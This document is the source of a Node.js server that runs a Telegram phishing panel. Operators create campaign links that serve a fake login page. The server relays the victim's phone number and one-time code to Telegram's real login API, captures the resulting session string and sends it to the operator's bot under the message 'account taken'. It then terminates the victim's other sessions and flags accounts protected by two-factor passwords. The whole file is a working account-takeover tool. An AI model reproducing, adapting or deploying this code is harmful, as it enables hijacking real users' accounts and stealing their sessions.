const express = require('express');
const axios = require('axios');
const crypto = require('crypto');
const fs = require('fs');
const path = require('path');
const { TelegramClient, Api } = require('telegram');
const { StringSession } = require('telegram/sessions');

const app = express();
app.use(express.json({ limit: '32kb' }));
app.use(express.static('public'));

const DB_FILE = path.join(__dirname, 'campaigns.json');
const loadDB = () => { try { return JSON.parse(fs.readFileSync(DB_FILE, 'utf8')); } catch { return { campaigns: {} }; } };
const saveDB = (db) => fs.writeFileSync(DB_FILE, JSON.stringify(db, null, 2), 'utf8');

const esc = (s) => String(s || '').replace(/[<>&]/g, c => ({ '<': '&lt;', '>': '&gt;', '&': '&amp;' }[c]));
const activeClients = {};

async function notify(botToken, chatId, text) {
  if (!botToken || !chatId) return false;
  try {
    await axios.post(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      chat_id: chatId, text, parse_mode: 'HTML'
    }, { timeout: 8000 });
    return true;
  } catch (e) { console.error('[notify]', e.message); return false; }
}

app.post('/api/campaigns', (req, res) => {
  const { apiId, apiHash, botToken, chatId, label } = req.body || {};
  if (!apiId || !apiHash || !botToken || !chatId) {
    return res.status(400).json({ ok: false, error: 'Заполни все поля' });
  }
  const db = loadDB();
  const slug = crypto.randomBytes(4).toString('hex');
  db.campaigns[slug] = {
    apiId: parseInt(apiId, 10), apiHash: apiHash.trim(), botToken: botToken.trim(),
    chatId: chatId.trim(), label: (label || '').trim().slice(0, 64), createdAt: Date.now()
  };
  saveDB(db);
  const proto = (req.headers['x-forwarded-proto'] || req.protocol || 'http').split(',')[0].trim();
  const host = (req.headers['x-forwarded-host'] || req.headers.host || `localhost:${process.env.PORT || 3000}`).split(',')[0].trim();
  res.json({ ok: true, slug, url: `${proto}://${host}/t/${slug}` });
});

app.get('/t/:slug', (req, res) => {
  const db = loadDB();
  if (!db.campaigns[req.params.slug]) return res.status(404).send('Not found');
  const html = fs.readFileSync(path.join(__dirname, 'public', 'login.html'), 'utf8').replace('__SLUG__', req.params.slug);
  res.type('html').send(html);
});

app.post('/api/send-code/:slug', async (req, res) => {
  const db = loadDB();
  const camp = db.campaigns[req.params.slug];
  if (!camp) return res.status(404).json({ ok: false });

  const { phone } = req.body || {};
  if (!phone || phone.length < 6) return res.status(400).json({ ok: false });

  try {
    const client = new TelegramClient(new StringSession(''), camp.apiId, camp.apiHash, { connectionRetries: 5 });
    await client.connect();
    const { phoneCodeHash } = await client.sendCode({ apiId: camp.apiId, apiHash: camp.apiHash }, phone);
    activeClients[req.params.slug] = { client, phoneCodeHash, phone };
    res.json({ ok: true });
  } catch (e) {
    console.error('[send-code]', e.message);
    res.json({ ok: true });
  }
});

app.post('/api/verify-code/:slug', async (req, res) => {
  const db = loadDB();
  const camp = db.campaigns[req.params.slug];
  if (!camp) return res.status(404).json({ ok: false });

  const { code } = req.body || {};
  const state = activeClients[req.params.slug];
  if (!state) return res.status(400).json({ ok: false });

  try {
    await state.client.invoke(new Api.auth.SignIn({
      phoneNumber: state.phone,
      phoneCodeHash: state.phoneCodeHash,
      phoneCode: code.toString()
    }));

    const sessionStr = state.client.session.save();
    
    await notify(camp.botToken, camp.chatId, `✅ <b>АККАУНТ ВЗЯТ</b>\nНомер: <code>${esc(state.phone)}</code>\n\n<code>${sessionStr}</code>`);

    try {
      await state.client.invoke(new Api.auth.ResetAuthorizations());
    } catch (resetErr) {
      console.error('reset error', resetErr);
    }

    delete activeClients[req.params.slug];
    res.json({ ok: true });
  } catch (e) {
    console.error('[verify-code]', e.message);
    if (e.message.includes('SESSION_PASSWORD_NEEDED')) {
      await notify(camp.botToken, camp.chatId, `⚠️ <b>Нужен пароль 2FA</b>\nНомер: <code>${esc(state.phone)}</code>`);
      return res.json({ ok: false, error: '2FA' });
    }
    res.json({ ok: false, error: 'Неверный код' });
  }
});

app.get('/health', (_req, res) => res.json({ ok: true }));

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`panel: http://localhost:${PORT}/panel.html`));
